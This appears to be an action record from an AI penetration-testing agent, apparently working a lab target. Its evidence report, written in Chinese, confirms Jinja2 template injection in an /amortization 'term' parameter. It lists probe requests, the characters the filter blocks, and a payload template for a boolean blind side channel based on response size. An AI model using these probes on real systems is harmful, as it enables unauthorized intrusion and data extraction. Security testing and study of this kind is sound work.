# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 注入点与引擎确认\n\n**注入点**: GET `/amortization?term=` (需携带 session cookie)\n\n**引擎确认: Jinja2 (Flask)**\n\n证据链:\n1. `term=7*7` → 200 OK, body 8370 bytes (49行表格) — 算术表达式被求值为49\n2. `term=60` → 200 OK, body 10064 bytes (60行表格) — 基线\n3. `term=60*(1==1)` → 200 OK, body 10064 bytes (60行) — 布尔条件 True*60=60, 确认布尔求值\n4. `term=6{7` → 400 \"forbidden characters\" — `{` 被过滤\n5. `term=${7*7}` → 400 — `$` 或 `{` 被过滤\n6. Server header: `Werkzeug/3.1.8 Python/3.9.25` → Flask → Jinja2 (默认模板引擎)\n\n**侧信道类型: 布尔盲注 (基于响应体长度/表格行数)**\n- True条件: `term=60*(1==1)` → 10064 bytes\n- False条件预期: `term=60*(1==2)` → 极小body (0行)\n- 差异幅度: ~10KB, 极易区分\n\n**过滤规则**: 禁止字符包含 `{` (可能还有 `$`)，但允许 `*` `+` `-` `/` `(` `)` `=` 数字字母\n\n**可用payload模板**: `term=\u003ccondition_expression\u003e` 直接求值为数字，控制表格行数作为侧信道","identifier":"confirm_jinja2_side_channel","next_movements":[{"id":"confirm_jinja2_via_amortization","op":"done"}]}
```

